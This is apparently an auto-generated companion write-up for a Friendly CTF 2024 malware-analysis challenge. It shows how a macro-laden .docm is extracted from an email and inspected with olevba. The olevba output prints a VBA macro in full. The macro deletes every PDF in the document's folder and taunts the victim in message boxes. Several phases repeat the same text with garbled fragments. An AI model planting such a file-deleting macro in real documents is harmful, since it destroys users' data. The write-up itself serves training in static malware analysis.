# Serie Algebre 416 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-35530CF3043FCFA2`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/Serie Algebre/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Serie%20Algebre/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

"DON'T EXECUTE THIS IN A FOLDER CONTAINING IMPORTANT FILES. YOU'VE BEEN WARNED!" My friend sent me these exercices. For some reason now, all of my academic material is getting deleted. Can you help me inspect the mail he sent me? Flag: <REDACTED_FLAG>

## Concept

"DON'T EXECUTE THIS IN A FOLDER CONTAINING IMPORTANT FILES. YOU'VE BEEN WARNED!" My friend sent me these exercices. For some reason now, all of my academic material is getting deleted. Can you help me inspect the mail he sent me? Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Serie Algebre 416 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TL;DR
- TL;DR (command 2)
- Static Analysis Using Oletools
- Static Analysis Using Oletools (command 2)

## Tools

python, file

## Phases

### analysis: TL;DR

open the .eml file with your email viewer (Outlook...) and extract the .docm file. Using a text editor and decoding the base64 data is also valid. Download and install the oletools python package The extracted script deletes every .pdf file in the local directory, and the flag is split in the two vbExclamation calls (message box). flag: <REDACTED_FLAG>

```bash
sudo -H pip install oletools
```

### analysis: TL;DR (command 2)

open the .eml file with your email viewer (Outlook...) and extract the .docm file. Using a text editor and decoding the base64 data is also valid. Download and install the oletools python package The extracted script deletes every .pdf file in the local directory, and the flag is split in the two vbExclamation calls (message box). flag: <REDACTED_FLAG>

```bash
olevba SerieAlgebre.docm
```

### analysis: Static Analysis Using Oletools

Opening the .docm file in Microsoft Word is not an optimal approach, especially for Linux users. Instead, we opted for oletools, a Python tool for static malware analysis. To extract and analyze macros from the Office document, we used the following command: We then get the following output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes. The first one Save me please... Securinets{W0nt_Help conatains the first

```bash
olevba SerieAlgebre.docm
```

**Expected:** output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes.

### analysis: Static Analysis Using Oletools (command 2)

Opening the .docm file in Microsoft Word is not an optimal approach, especially for Linux users. Instead, we opted for oletools, a Python tool for static malware analysis. To extract and analyze macros from the Office document, we used the following command: We then get the following output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes. The first one Save me please... Securinets{W0nt_Help conatains the first

```bash
olevba 0.60.2 on Python 3.11.9 - http://decalage.info/python/oletools
===============================================================================
FILE: SerieAlgebre.docm
Type: OpenXML
WARNING  For now, VBA stomping cannot be detected for files in memory
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls
in file: word/vbaProject.bin - OLE stream: 'VBA/ThisDocument'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
(empty macro)
-------------------------------------------------------------------------------
VBA MACRO NewMacros.bas
in file: word/vbaProject.bin - OLE stream: 'VBA/NewMacros'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
Sub Corrige()
    Dim folderPath As String
    Dim fileName As String
    Dim fileExtension As String
    Dim fileSystem As Object

    folderPath = ThisDocument.Path

    If folderPath = "" Then
        MsgBox "Save me please... Securinets{W0nt_Help", vbExclamation
        Exit Sub
    End If

    Set fileSystem = CreateObject("Scripting.FileSystemObject")

    fileName = Dir(folderPath & "\*.*")
    Do While fileName <> ""
        fileExtension = LCase(fileSystem.GetExtensionName(fileName))
        If fileExtension = "pdf" Then
            On Error Resume Next
            fileSystem.DeleteFile folderPath & "\" & fileName
            On Error GoTo 0
        End If
        fileName = Dir
    Loop
    Set fileSystem = Nothing
    MsgBox "HHAHHAHA you lost all your pdfss _Y0u_4nym0re}", vbExclamation
End Sub

+----------+--------------------+---------------------------------------------+
|Type      |Keyword             |Description                                  |
+----------+--------------------+---------------------------------------------+
|Suspicious|CreateObject        |May create an OLE object                     |
+----------+--------------------+---------------------------------------------+
```

**Expected:** output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes.

### analysis: Static Analysis Using Oletools (command 3)

Opening the .docm file in Microsoft Word is not an optimal approach, especially for Linux users. Instead, we opted for oletools, a Python tool for static malware analysis. To extract and analyze macros from the Office document, we used the following command: We then get the following output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes. The first one Save me please... Securinets{W0nt_Help conatains the first

```bash
fileName = Dir(folderPath & "\*.*")
    Do While fileName <> ""
        fileExtension = LCase(fileSystem.GetExtensionName(fileName))
        If fileExtension = "pdf" Then
            On Error Resume Next
            fileSystem.DeleteFile folderPath & "\" & fileName
            On Error GoTo 0
        End If
        fileName = Dir
    Loop
```

**Expected:** output This script to sumarize, deletes the pdf files stored in the directory that contains the docm file while displaying two message boxes.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/Serie Algebre/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Serie%20Algebre/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
